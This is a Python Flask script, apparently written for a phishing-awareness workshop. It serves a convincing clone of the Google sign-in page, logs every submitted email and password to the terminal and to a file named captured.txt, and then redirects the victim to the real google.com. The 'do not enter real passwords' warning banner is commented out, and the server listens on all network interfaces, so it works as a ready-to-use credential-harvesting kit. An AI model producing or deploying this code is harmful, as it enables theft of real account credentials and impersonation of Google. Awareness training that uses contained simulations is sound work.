from flask import Flask, request, render_template_string, redirect

app = Flask(__name__)

# This is the fake Google login page (HTML as a string)
FAKE_LOGIN_PAGE = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Sign in - Google Accounts</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: 'Google Sans', 'Roboto', Arial, sans-serif;
        }
        body {
            background-color: #fff;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            margin: 0;
        }
        .card {
            width: 450px;
            padding: 48px 40px 36px;
            border: 1px solid #dadce0;
            border-radius: 8px;
            text-align: center;
        }
        .logo {
            width: 75px;
            margin-bottom: 20px;
        }
        h1 {
            font-size: 24px;
            font-weight: 400;
            margin-bottom: 8px;
        }
        .sub {
            color: #5f6368;
            font-size: 16px;
            margin-bottom: 32px;
        }
        input {
            width: 100%;
            padding: 13px 15px;
            margin: 8px 0;
            border: 1px solid #dadce0;
            border-radius: 4px;
            font-size: 16px;
            outline: none;
        }
        input:focus {
            border-color: #1a73e8;
        }
        button {
            background-color: #1a73e8;
            color: white;
            border: none;
            border-radius: 4px;
            padding: 12px;
            font-size: 14px;
            font-weight: 500;
            width: 100%;
            margin-top: 20px;
            cursor: pointer;
        }
        button:hover {
            background-color: #1765cc;
        }
        .footer {
            margin-top: 32px;
            font-size: 14px;
            color: #5f6368;
        }
        .warning-banner {
            background-color: #fce8e6;
            border-left: 6px solid #d93025;
            padding: 12px;
            margin-bottom: 20px;
            font-size: 13px;
            text-align: left;
            color: #d93025;
        }
    </style>
</head>
<body>
    <div class="card">
        <!-- <div class="warning-banner">
            ⚠️ WORKSHOP SIMULATION – Do not enter real passwords.
        </div> -->
        <img class="logo" src="https://www.google.com/images/branding/googlelogo/2x/googlelogo_color_92x30dp.png" alt="Google">
        <h1>Sign in</h1>
        <div class="sub">to continue to Gmail</div>
        
        <form method="POST" action="/capture">
            <input type="email" name="email" placeholder="Email or phone" required autofocus>
            <input type="password" name="password" placeholder="Password" required>
            <button type="submit">Next</button>
        </form>
        <div class="footer">
            <a href="#">Forgot email?</a> &nbsp;|&nbsp; <a href="#">Create account</a>
        </div>
    </div>
</body>
</html>
"""

@app.route('/')
def index():
    # Serve the fake login page
    return render_template_string(FAKE_LOGIN_PAGE)

@app.route('/capture', methods=['POST'])
def capture():
    email = request.form.get('email', '')
    password = request.form.get('password', '')
    
    # Log to terminal (visible during demo)
    print("\n" + "="*50)
    print("🔐 SIMULATED PHISHING CAPTURE 🔐")
    print(f"Email:    {email}")
    print(f"Password: {password}")
    print("="*50 + "\n")
    
    # Also save to a local file (so you can show them after)
    with open("captured.txt", "a") as f:
        f.write(f"Email: {email} | Password: {password}\n")
    
    # Redirect to the real Google site (makes it look "convincing")
    return redirect("https://www.google.com")

if __name__ == '__main__':
    print("\n🚀 Phishing simulation server running at http://localhost:5000")
    print("📂 Captured credentials will appear here and in 'captured.txt'")
    print("⚠️ Press CTRL+C to stop the server\n")
    app.run(debug=True, host='0.0.0.0', port=5000)